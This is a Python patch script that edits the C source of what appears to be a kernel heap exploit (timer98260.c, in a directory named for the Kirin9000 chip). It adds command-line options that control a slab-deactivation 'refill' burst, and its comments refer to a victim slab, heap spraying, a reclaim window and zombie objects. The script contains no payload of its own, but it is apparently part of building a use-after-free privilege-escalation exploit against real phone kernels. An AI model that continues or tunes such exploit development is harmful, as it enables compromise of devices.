p = r'E:\Kirin9000-43499\work\timer-98260\src\timer98260.c'
s = open(p, encoding='utf-8').read()

s = s.replace("""    /* 3. deactivate the victim slab so the empty slab is actually discarded */
    refill_free_on_cpu5(3 * TIMER_OBJS_PER_SLAB);
    churn_timers(CHURN);
    if (g_verbose)
        dump_slab("after-refill");""",
"""    /* 3. deactivate the victim slab so the empty slab is actually discarded.
     *    --norefill skips this (it costs ~50ms of extra exposure). */
    if (!cfg->norefill) {
        refill_free_on_cpu5(cfg->refill);
        churn_timers(CHURN);
        if (g_verbose)
            dump_slab("after-refill");
    }""")

s = s.replace("""    int keep_zombie_on_miss;
    int dry;           /* trigger only: no drain, no spray, no reclaim window */""",
              """    int keep_zombie_on_miss;
    int dry;           /* trigger only: no drain, no spray, no reclaim window */
    int norefill;      /* skip the slab-deactivation burst */
    int refill;        /* objects in the deactivation burst */""")

s = s.replace("""    cfg.dry = 0;""", """    cfg.dry = 0;
    cfg.norefill = 0;
    cfg.refill = 3 * TIMER_OBJS_PER_SLAB;""")

s = s.replace("""        else if (!strcmp(argv[i], "--dry"))
            cfg.dry = 1;""",
              """        else if (!strcmp(argv[i], "--dry"))
            cfg.dry = 1;
        else if (!strcmp(argv[i], "--norefill"))
            cfg.norefill = 1;
        else if (!strcmp(argv[i], "--refill") && i + 1 < argc)
            cfg.refill = atoi(argv[++i]);""")

open(p, 'w', encoding='utf-8', newline='\n').write(s)
print('patched')
